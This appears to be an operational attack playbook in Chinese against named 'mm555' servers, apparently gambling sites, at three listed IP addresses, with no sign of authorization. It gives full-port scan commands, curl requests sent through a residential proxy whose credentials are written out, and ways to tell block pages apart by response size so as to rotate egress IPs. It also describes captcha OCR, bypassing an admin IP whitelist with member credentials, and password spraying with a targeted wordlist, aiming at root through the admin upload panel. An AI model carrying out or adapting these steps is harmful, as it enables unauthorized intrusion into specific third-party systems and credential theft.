# mm555 族源站攻击面收口 + 403 三态判据（通道判型）

## 一、结论（打同类目标时的三条定音情报）

1. **DB 直连无路**：三台源站全端口只开 22/80/443。MSSQL 1433 / MySQL 3306 / Redis 6379 全部不对外 → 拿 root 只能走 Web 后台：管理线登录（口令）→ `/System/SysConfig`（取 DB 连接串）→ `/System/Index`（上传面）。别在 DB 直连上花时间。
2. **403 有三种，字节结构与回体完全不同，可作三态 oracle 判定当前卡在哪一层**：
   - `403 / ~11.5KB` geo 拦截页（源站应用层地区白名单）→ 换出口（CliProxy region-TW/CN 小写，每发换 sid）。
   - `403 / 5396B` CF「Just a moment」→ 裸域名走 CF 正门，别打，直接 Host 碰撞源站。
   - `403 / 128B` JSON `{"State":1007,"Msg":"访问已被安全策略拦截…","Key":"IP_BLOCKED","Data":"<出口IP>"}` → 该出口 IP 被目标安全策略拉黑，立刻换 sid/换区，与 geo 无关。
3. **会员口令可越 admin 级 IP 白名单直达口令层**（复核成立，详见既有条目 mm555-adminline-account-level-ip-whitelist-pass-as-member-credentials）。

## 二、复现步骤

### 1. 全端口收口（证 DB 直连无路）
```bash
naabu -host 216.250.97.6,216.250.96.42,194.29.186.171 -p - -rate 800 -o ports_full.txt
```
判据：三台均只回 `22,80,443`。证否条件：若出现 1433/6379 开放 → 本结论作废，转 DB 直连/未授权路线。

### 2. vhost × 落点矩阵（经干净出口）
```bash
curl -sk -x http://hcsu1286798-region-TW-sid-<新sid>-t-15:ddf168@us2.cliproxy.io:3010 \
  -H 'Host: 30107071-xy8.mm555.co' https://216.250.97.6/Member/Login
```
- `30107071-xy8 @216.250.97.6`：GET / = 200/8364「管理员登录」；/Member/Login = 200/7747 含 `id="pubkey"`（RSA PKCS1_v1_5）。
- `9299967204-xy8 @216.250.97.6`：GET / = 200/7974「用户登录」；/Member/Login = 200/7024。
- `69920297-wuh5 @194.29.186.171`：/ 与 /Member/Login 均 200/0B 空体 → vhost 已撤/迁移，同源站别台再试。

### 3. 39B/49B 白名单二元 oracle（管理线账号分层）
前置：`/Free/VCode?_=<ts>` → ddddocr 识别四位码；登录页 `textarea#pubkey` 取 RSA 公钥，password 用 PKCS1_v1_5 加密后 base64。
```
POST /Member/AjaxLogin?_=<rand>
Host: 30107071-xy8.mm555.co
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

account=<账号>&password=<RSA_base64>&code=<ocr>&mfacode=
```
判据（均 200）：
- `39B {"State":-1,"Msg":"登入的IP无效!"}` → 该账号绑 admin 级 IP 白名单（对照：admin/a12345678 恒 39B）。
- `49B {"State":-1,"Msg":"用户名或密码不正确!"}` → 已越过白名单层，只卡口令（实测 mp555 会员凭据复现 3 次 49B）。
- `78B Key:04「该帐号已经被锁定，请与上级联系!」` → 会员账号在用户线被锁，非通道问题。

### 4. IP_BLOCKED 第三态 403 的触发与识别
对口令 spray 连打约 21 发后（同出口）：
```
403 / 128B {"State":1007,"Msg":"访问已被安全策略拦截，如需恢复请联系客服。","Key":"IP_BLOCKED","Data":"<出口IP>"}
```
与 geo 403/11.5KB、CF 403/5396 字节与 JSON 结构完全不同 → 一眼分层。命中即换 sid 重来，不必降速等解封。

## 三、辅助面确认（省时间）
- 用户线 `/System/Index`、`/System/SysConfig`、`/Agent/Index` 未登录 404/0B；`/Member/Index` 302→`/Home/Index`；`/default/adminscript.min.js` 200/67430（仅管理端构建 60596+ 才含后台路由）；`/default/` 目录列举 404。
- 管理员登录页字段仅 account/password/code/mfacode，无注册无找回 → 口令 spray 是唯一入口。

## 四、失败常见原因
1. 直连源站全 403/11.5KB 或 000 → 出口 geo 被拦/失活，CliProxy region 写**小写**（cn/tw），大写报 connect proxy error；每发换 sid。
2. 49B 打了半天全是同文 → 本族部分线（如 wuh5）49B 与虚构账号同文，无账号存在性 oracle，直接上口令库批量，别做枚举。
3. 回 200/0B → 打到已撤 vhost，换同源站其它线路 vhost 再 Host 碰撞。
4. 请求被本机代理污染 → requests 加 `trust_env=False` 或 curl `--noproxy '*'`。

## 五、证伪条件
- mp555 任一口令变体在管理线回 `State:1` → 「管理端口令缺失」解除，直接登后台。
- naabu 补扫出现 1433/6379 → 「DB 无直连」推翻。
- 会员锁出现非 Key:04 回显 → 锁自解，可回用户线打投注面。

## 六、配套产物（task#23 执行机 /opt/artex/data/tasks/23/i3219）
- `chk_lock.py` 会员锁 3 发复核（0623/1126/6488 全 78B Key:04）
- `lockprobe.py` 管理线 mp555 越白名单探针
- `mp555_login.py` RSA+ddddocr 单发复现（code=3383 → 49B）
- `ports_full.txt` naabu 全端口结果
- `spray.py`/`spray.log` wuh5 admin spray（第 92 行捕获 IP_BLOCKED）
- `pws2.txt` 76 条租户/品牌/DB 用户名靶向口令表（xy8 变体、mm555/MM555、H5KJ/NMCHK6 库名、69920297/30107071 DB 用户名、通用强口令）
- `poll_lock.py` 会员锁自解轮询器（40s/发）